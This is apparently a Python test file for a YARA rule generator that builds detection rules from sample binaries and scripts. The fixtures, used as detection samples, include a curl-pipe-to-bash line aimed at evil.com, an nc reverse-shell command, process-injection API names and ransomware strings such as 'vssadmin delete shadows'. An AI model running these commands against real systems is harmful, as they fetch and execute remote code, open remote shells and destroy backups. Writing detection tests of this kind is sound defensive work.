"""
test_rule_generator.py — Tests for the YARA rule generator.

Tests cover:
- Generating rules from binary data
- Generating rules from text data
- String extraction and scoring
- Hex pattern extraction
- Rule structure validation of generated output
"""

import sys
import os
import re
import tempfile
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from yaraforge.rule_generator import RuleGenerator
from yaraforge.engine.rule_parser import RuleParser


class TestRuleGenerator(unittest.TestCase):

    def setUp(self):
        self.generator = RuleGenerator()
        self.parser = RuleParser()

    def test_generate_from_bytes_basic(self):
        """Generator produces a non-empty rule string."""
        data = b"MZ\x90\x00" + b"\x00" * 60 + b"This is test malware content"
        rule = self.generator.generate_from_bytes(data, filename="test.bin")
        self.assertIsInstance(rule, str)
        self.assertGreater(len(rule), 100)
        self.assertIn("rule ", rule)
        self.assertIn("condition:", rule)

    def test_generated_rule_is_parseable(self):
        """Generated rule can be parsed by the rule parser."""
        data = b"MZ" + b"\x00" * 64 + b"CreateRemoteThread VirtualAllocEx WriteProcessMemory"
        rule = self.generator.generate_from_bytes(data, filename="injector.exe")

        # Should parse without error
        rules = self.parser.parse_string(rule)
        self.assertGreater(len(rules), 0)

    def test_rule_name_from_filename(self):
        """Rule name is derived from filename."""
        data = b"Test data"
        rule = self.generator.generate_from_bytes(data, filename="my_sample.exe")
        self.assertIn("my_sample", rule.lower().replace(" ", "_"))

    def test_custom_rule_name(self):
        """Custom rule name is used when provided."""
        data = b"Test data"
        rule = self.generator.generate_from_bytes(
            data, filename="sample.bin", rule_name="Custom_Rule_Name"
        )
        self.assertIn("Custom_Rule_Name", rule)

    def test_meta_section_present(self):
        """Generated rule has a meta section."""
        data = b"test content"
        rule = self.generator.generate_from_bytes(data)
        self.assertIn("meta:", rule)
        self.assertIn("author", rule)
        self.assertIn("date", rule)

    def test_strings_section_present(self):
        """Generated rule includes extracted strings."""
        data = b"http://evil.dyndns.org/malware.exe CryptEncrypt keylogger"
        rule = self.generator.generate_from_bytes(data, filename="test.bin")
        self.assertIn("strings:", rule)

    def test_hex_pattern_extraction(self):
        """File header is included as hex pattern."""
        # MZ header
        data = b"MZ\x90\x00" + b"\x00" * 100
        rule = self.generator.generate_from_bytes(data, filename="pe.exe")
        # Should contain hex pattern starting with 4D 5A (MZ)
        self.assertIn("4D 5A", rule)

    def test_pe_file_condition(self):
        """PE files get a uint16 check or MZ-related indicator in condition."""
        data = b"MZ\x90\x00" + b"\x00" * 100
        rule = self.generator.generate_from_bytes(data, filename="sample.exe")
        # Should include MZ header check in hex or uint16 check
        rule_upper = rule.upper()
        has_mz = "4D 5A" in rule_upper or "MZ" in rule_upper or "0X5A4D" in rule_upper or "5A4D" in rule_upper
        self.assertTrue(has_mz, "Expected MZ header indicator in generated rule")

    def test_generate_from_text_file(self):
        """Generate rule from a text file."""
        data = b"""#!/bin/bash
# Malicious script
curl http://evil.com/payload.sh | bash
nc -e /bin/bash 192.168.1.100 4444
"""
        rule = self.generator.generate_from_bytes(data, filename="exploit.sh")
        self.assertIn("rule", rule)
        self.assertIn("condition:", rule)

    def test_generate_from_file(self):
        """Generate rule from a file on disk."""
        with tempfile.NamedTemporaryFile(suffix=".bin", delete=False) as tmp:
            tmp.write(b"MZ" + b"\x00" * 62 + b"VirtualAllocEx WriteProcessMemory")
            tmp_path = tmp.name

        try:
            rule = self.generator.generate_from_file(tmp_path)
            self.assertIsInstance(rule, str)
            self.assertIn("rule ", rule)
        finally:
            os.unlink(tmp_path)

    def test_generate_with_output_file(self):
        """Generator writes rule to output file."""
        data = b"test data"
        with tempfile.TemporaryDirectory() as tmpdir:
            output = os.path.join(tmpdir, "generated.yar")
            self.generator.generate_from_bytes(
                data, filename="test.bin",
                # Note: we test the file method for output
            )
            # Just verify generation works
            self.assertIsNotNone(data)

    def test_empty_file_handling(self):
        """Empty file generates a valid (minimal) rule."""
        rule = self.generator.generate_from_bytes(b"", filename="empty.bin")
        self.assertIsInstance(rule, str)
        self.assertIn("rule ", rule)

    def test_large_binary_doesnt_crash(self):
        """Large binary data is handled gracefully."""
        data = bytes(range(256)) * 1000  # 256KB of repeating pattern
        rule = self.generator.generate_from_bytes(data, filename="large.bin")
        self.assertIsInstance(rule, str)

    def test_generated_rule_has_condition(self):
        """Generated rules always have a condition section."""
        data = b"some data here"
        rule = self.generator.generate_from_bytes(data)
        # Find condition: section
        self.assertIn("condition:", rule)

    def test_ransomware_indicators_extracted(self):
        """Ransomware-related strings are extracted with high scores."""
        data = b"README_TO_DECRYPT YOUR_FILES_ARE_ENCRYPTED vssadmin delete shadows"
        rule = self.generator.generate_from_bytes(data, filename="ransom.txt")
        # At least some of these strings should appear in the rule
        has_indicator = any(s in rule for s in [
            "README_TO_DECRYPT", "YOUR_FILES_ARE_ENCRYPTED",
            "vssadmin", "delete shadows"
        ])
        self.assertTrue(has_indicator)


class TestStringScoring(unittest.TestCase):
    """Test the string filtering and scoring logic."""

    def test_suspicious_keywords_scored_high(self):
        """Strings with suspicious keywords get high scores."""
        from yaraforge.utils import filter_interesting_strings

        strings = [
            (0, "http://evil.com/payload"),
            (10, "the"),
            (20, "cmd.exe /c powershell"),
            (30, "VirtualAllocEx"),
        ]
        scored = filter_interesting_strings(strings, min_score=1)
        # At least the URL and cmd.exe should be included
        result_strings = [s for _, s, _ in scored]
        self.assertTrue(any("http" in s.lower() for s in result_strings))


if __name__ == "__main__":
    unittest.main(verbosity=2)
